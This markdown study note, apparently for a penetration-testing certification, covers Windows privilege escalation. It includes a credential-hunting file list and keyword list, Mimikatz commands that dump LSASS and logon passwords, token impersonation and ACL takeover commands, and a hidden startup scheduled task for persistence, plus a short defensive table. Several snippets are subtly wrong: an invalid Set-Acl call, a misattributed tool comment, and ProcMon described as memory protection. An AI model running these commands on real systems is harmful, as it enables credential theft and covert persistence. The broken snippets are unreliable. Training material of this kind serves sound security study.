```markdown
---
tags:
  - cpts
  - penetration-testing
  - windows-privilege-escalation
date: "2023-10-19"
status: complete
difficulty: intermediate
---

# Windows Privilege Escalation

> **🎯 Objective:** Master systematic approaches to elevating privileges from a low-privileged user account to local administrator or system-level access.

---

## 📋 Overview

Windows privilege escalation techniques for penetration testing and CPTS preparation. This section covers systematic approaches to elevating privileges from a low-privileged user account to local administrator or system-level access.

**Key Concepts:**
- Situational awareness
- Initial enumeration
- Communication with processes
- Token impersonation attacks (Potato techniques)
- LSASS memory dumping and SYSTEM privilege escalation
- File ownership takeover and ACL manipulation
- Event log analysis and credential extraction from command lines

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
whoami /all
Get-Process
Get-Service
Get-ScheduledTask
ipconfig /all
Get-WmiObject Win32_Product
Get-MpComputerStatus
icacls <file/folder>
```

### Service-Specific Enumeration
```bash
nmap -sS -O <target_ip>
crackmapexec smb <target_ip> -u <username> -p <password>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak permissions on service binaries | Unauthorized access to critical services | High |
| Unquoted service paths | Path injection and privilege escalation | Medium |
| SeDebugPrivilege misconfiguration | LSASS memory dumping and SYSTEM privilege escalation | Critical |
| Backup Operators group membership | NTDS.dit extraction and domain compromise | Critical |
| Event log readers with high privileges | Credential theft from command lines | High |

### Misconfiguration Checklist
- [ ] Weak permissions on service binaries
- [ ] Unquoted service paths
- [ ] SeDebugPrivilege misconfiguration
- [ ] Backup Operators group membership
- [ ] Event log readers with high privileges

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Token Impersonation Attacks (Potato Techniques)
```bash
# Example command for token impersonation attack using PowerSploit's Invoke-TokenManipulation.ps1
Invoke-TokenManipulation -Impersonate <target_user>
```

### Attack Vector 2: LSASS Memory Dumping and SYSTEM Privilege Escalation
```bash
# Example command to dump LSASS memory using Mimikatz
mimikatz.exe "privilege::debug" "lsadump::lsa /inject /name:msv"
```

### Attack Vector 3: File Ownership Takeover and ACL Manipulation
```powershell
# Example PowerShell script for file ownership takeover
Set-Acl -Path <file_path> -AclObject (Get-Acl <file_path>).Owner("<target_user>")
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example command to escalate privileges using PowerUp's Get-PowerView.ps1
Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"'
```

### Persistence & Lateral Movement
```powershell
# Example PowerShell script for persistence via scheduled tasks
$action = New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\path\to\malicious.ps1'
$trigger = New-ScheduledTaskTrigger -AtStartup
Register-ScheduledTask -Action $action -Trigger $trigger -TaskName "Malicious Task" -Description "Persistence Mechanism"
```

---

## 🗺️ Exam Mental Model

```text
Windows Privilege Escalation
├── Situational Awareness
│   ├── Network Enumeration
│   └── Security Protections
├── Initial Enumeration
│   ├── System Info
│   ├── Processes
│   ├── Users & Groups
│   └── Services
├── Communication with Processes
└── Attack Vectors
    ├── Token Impersonation Attacks (Potato Techniques)
    ├── LSASS Memory Dumping and SYSTEM Privilege Escalation
    ├── File Ownership Takeover and ACL Manipulation
```

> [!SUCCESS] Windows Privilege Escalation Rule of Thumb
> Always check for weak permissions, unquoted service paths, SeDebugPrivilege misconfigurations, Backup Operators group membership, and event log readers with high privileges.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Token Impersonation Attacks (Potato Techniques) | Monitor for unusual token manipulation activities | Implement strict least privilege policies |
| LSASS Memory Dumping and SYSTEM Privilege Escalation | Use memory protection tools like ProcMon to detect unauthorized access attempts | Harden security configurations, use secure password management practices |
| File Ownership Takeover and ACL Manipulation | Regularly audit file system permissions and ownerships | Enforce strong DACL settings |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Systematic enumeration is crucial for identifying privilege escalation opportunities.
> 2. Common misconfigurations include weak service permissions, unquoted paths, and SeDebugPrivilege misuse.
> 3. Persistence mechanisms can be established through scheduled tasks and registry modifications.

---

## 🔗 Related Topics

- [[Windows Built-in Groups]]
- [[SeImpersonate & SeAssignPrimaryToken]]
- [[SeDebugPrivilege]]

---

## 🧪 Practice

- [ ] HTB Room: Windows Privilege Escalation
- [ ] CTF Challenge: PrivEsc Lab
- [ ] Reproduce exploit manually without tools
```